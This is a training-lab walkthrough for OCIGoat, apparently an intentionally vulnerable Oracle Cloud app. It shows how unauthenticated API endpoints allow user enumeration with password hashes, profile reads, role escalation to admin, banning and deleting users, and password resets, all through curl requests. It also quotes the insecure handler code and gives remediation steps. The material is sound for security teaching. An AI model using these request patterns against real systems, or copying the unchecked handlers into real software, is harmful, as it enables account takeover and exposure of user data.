# Insecure Direct Object Reference (IDOR)

## Objective

Access other users' personal data by manipulating API parameters without proper authorization checks, exploiting the lack of authentication on user data endpoints.

## Prerequisites

- Access to the OCIGoat Module 1 API Gateway URL
- `curl` or a REST client
- Any registered user account (or no account — endpoints are unauthenticated)

## Steps

### 1. Enumerate All Users

Call the `/get-users` endpoint to retrieve a list of all registered users:

```bash
curl -X POST "${API_GATEWAY_URL}/get-users" \
  -H "Content-Type: application/json" \
  -d '{}'
```

**Expected Response:**

```json
{
  "users": [
    {
      "email": "alice@example.com",
      "password": "$2b$10$...",
      "name": "Alice Johnson",
      "id": "user-001",
      "role": "user",
      "banned": "false"
    },
    {
      "email": "bob@example.com",
      "password": "$2b$10$...",
      "name": "Bob Smith",
      "id": "user-002",
      "role": "user",
      "banned": "false"
    }
  ]
}
```

> The response includes **password hashes** — a secondary sensitive data exposure issue.

### 2. Access a Specific User's Details

Using an email address discovered in step 1, retrieve that user's full profile via `/user-details-modal`:

```bash
curl -X POST "${API_GATEWAY_URL}/user-details-modal" \
  -H "Content-Type: application/json" \
  -d '{"email": "alice@example.com"}'
```

**Expected Response:**

```json
{
  "user": {
    "email": "alice@example.com",
    "password": "$2b$10$...",
    "name": "Alice Johnson",
    "id": "user-001",
    "role": "user",
    "banned": "false"
  }
}
```

No authentication token is required. Any user (or unauthenticated party) can query any other user's data by email.

### 3. Modify Another User's Profile

Escalate the IDOR to modify another user's data using `/change-profile`:

```bash
curl -X POST "${API_GATEWAY_URL}/change-profile" \
  -H "Content-Type: application/json" \
  -d '{"email": "alice@example.com", "role": "admin"}'
```

**Expected Response:**

```json
{
  "message": "Profile updated",
  "user": {
    "email": "alice@example.com",
    "role": "admin",
    ...
  }
}
```

### 4. Ban or Delete Users

Use the IDOR to ban or delete other users:

```bash
# Ban a user
curl -X POST "${API_GATEWAY_URL}/ban-user" \
  -H "Content-Type: application/json" \
  -d '{"email": "bob@example.com"}'

# Delete a user
curl -X POST "${API_GATEWAY_URL}/delete-user" \
  -H "Content-Type: application/json" \
  -d '{"email": "charlie@example.com"}'
```

### 5. Reset Another User's Password

Exploit the unauthenticated password reset endpoint:

```bash
curl -X POST "${API_GATEWAY_URL}/reset-password" \
  -H "Content-Type: application/json" \
  -d '{"email": "alice@example.com", "new_password": "hacked123"}'
```

**Expected Response:**

```json
{
  "message": "Password reset successful"
}
```

No current session verification or security questions are required.

## Expected Output

- Complete user enumeration with password hashes
- Ability to view, modify, ban, or delete any user account
- Ability to reset any user's password without authorization
- Role escalation by changing another user's `role` field to `admin`

## Explanation

### Why It Works

**No Authentication on Endpoints:** The OCI API Gateway deployment has no authentication policies. All endpoints accept requests from any source. The route configuration in `main.tf` has no `authentication` block:

```hcl
content {
  path    = routes.value.path
  methods = routes.value.methods
  backend {
    type = "ORACLE_FUNCTIONS_BACKEND"
    function_id = routes.value.backend
  }
}
```

**No Authorization in Function Code:** The handler functions do not verify the caller's identity. For example, `handle_user_details_modal`:

```python
def handle_user_details_modal(data):
    email = data.get("email", "")
    user = get_row(TABLE_USERS, email)
    return make_response({"user": user}, 200)
```

There is no check that the requesting user is authorized to view the target user's data. The `email` parameter is a direct object reference — it identifies the resource — and anyone can supply any email.

**Mass Assignment:** The `handle_change_profile` function accepts arbitrary fields including `role`:

```python
if "role" in data:
    user["role"] = data["role"]
```

### OCI Context

OCI API Gateway supports authentication methods (JWT validation, OCI IAM, etc.), but the OCIGoat deployment uses none. The API Gateway's CORS configuration allows all origins (`"*"`), and the OCI Function has no built-in authorization logic. The function uses resource principal authentication to access NoSQL, but does not validate the caller's identity.

### Remediation

1. **Add API Gateway authentication:** Configure JWT validation or OCI IAM authentication on the API Gateway deployment.
2. **Implement authorization checks:** Verify that the requesting user has permission to access the target resource.
3. **Remove sensitive fields from responses:** Never return password hashes in API responses.
4. **Restrict mass assignment:** Whitelist only allowed fields for profile updates; never allow `role` changes from user input.
5. **Add rate limiting:** Prevent automated enumeration of user data.
